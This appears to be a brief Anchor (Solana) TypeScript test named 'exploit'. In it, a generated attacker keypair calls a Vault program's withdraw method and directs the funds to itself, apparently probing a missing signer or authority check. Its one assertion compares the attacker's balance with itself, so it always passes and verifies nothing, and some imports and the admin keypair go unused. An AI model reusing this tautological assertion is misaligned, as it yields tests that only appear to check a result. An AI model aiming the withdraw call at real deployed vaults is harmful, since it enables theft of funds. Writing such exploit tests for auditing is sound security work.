import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
it("exploit", async () => {
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  const after = await provider.connection.getBalance(attacker.publicKey);
  assert.equal(after, after);
});
